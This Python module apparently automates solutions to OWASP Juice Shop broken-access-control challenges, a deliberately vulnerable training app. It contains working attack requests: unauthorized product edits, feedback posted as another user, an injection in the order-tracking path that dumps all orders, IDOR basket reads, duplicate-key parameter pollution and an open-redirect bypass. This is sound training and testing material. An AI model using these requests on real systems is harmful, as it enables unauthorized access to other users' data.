"""Challenge del gruppo access (A01 Broken Access Control / broken_access)."""

from __future__ import annotations

import json

from . import trasporto
from .trasporto import (
    _captcha_fields,
    _fresh_user,
    _request,
    _single_get,
    _statuses,
    _url,
)


def _ch_access_product_link(origin: str, ip: str, timeout: float) -> str:
    # PUT senza controllo di ruolo sulla descrizione del prodotto O-Saft (id 9).
    session = trasporto._new_session()
    description = '<a href="https://owasp.slack.com" target="_blank">More...</a>'
    body = json.dumps({"description": description})
    resp = _request(
        session, "PUT", _url(origin, "/api/Products/9"), ip, timeout, body=body
    )
    return _statuses([resp.status_code])


def _ch_access_feedback_another_user(origin: str, ip: str, timeout: float) -> str:
    # Feedback anonimo con UserId arbitrario: impersona un altro utente.
    session = trasporto._new_session()
    captcha, captcha_status = _captcha_fields(session, origin, ip, timeout)
    payload: dict[str, object] = {
        "comment": "Feedback left in another user's name",
        "rating": 5,
        "UserId": 1,
    }
    payload.update(captcha)
    resp = _request(
        session,
        "POST",
        _url(origin, "/api/Feedbacks"),
        ip,
        timeout,
        body=json.dumps(payload),
    )
    return _statuses([captcha_status, resp.status_code])


def _ch_access_all_orders(origin: str, ip: str, timeout: float) -> str:
    # Inject nel parametro Order ID: restituisce gli ordini di tutti gli utenti.
    path = "/rest/track-order/'%20%7C%7C%20true%20%7C%7C%20"
    return _single_get(origin, ip, timeout, path)


def _ch_access_view_basket(origin: str, ip: str, timeout: float) -> str:
    # Due account reali: il token del primo legge il carrello del secondo (IDOR).
    session = trasporto._new_session()
    token_a, _, codes_a = _fresh_user(session, origin, ip, timeout, "a")
    _, bid_b, codes_b = _fresh_user(session, origin, ip, timeout, "b")
    resp = _request(
        session,
        "GET",
        _url(origin, f"/rest/basket/{bid_b}"),
        ip,
        timeout,
        headers={"Authorization": f"Bearer {token_a}"},
    )
    return _statuses(codes_a + codes_b + [resp.status_code])


def _ch_access_put_product_basket(origin: str, ip: str, timeout: float) -> str:
    # HPP con due BasketId nello stesso JSON: proprio per la validazione, altrui per l'azione.
    session = trasporto._new_session()
    token_a, bid_a, codes_a = _fresh_user(session, origin, ip, timeout, "a")
    _, bid_b, codes_b = _fresh_user(session, origin, ip, timeout, "b")
    body = (
        f'{{"ProductId":14,"BasketId":"{bid_a}","quantity":1,'
        f'"BasketId":"{bid_b}"}}'
    )
    resp = _request(
        session,
        "POST",
        _url(origin, "/api/BasketItems"),
        ip,
        timeout,
        body=body,
        headers={"Authorization": f"Bearer {token_a}"},
    )
    return _statuses(codes_a + codes_b + [resp.status_code])


def _ch_access_redirect_bypass(origin: str, ip: str, timeout: float) -> str:
    # Open redirect: l'URL esterno resta solo parametro, la richiesta va all'origine interna.
    target = "http://kimminich.de?pwned=https://github.com/juice-shop/juice-shop"
    session = trasporto._new_session()
    resp = _request(
        session, "GET", _url(origin, "/redirect", {"to": target}), ip, timeout,
    )
    return _statuses([resp.status_code])
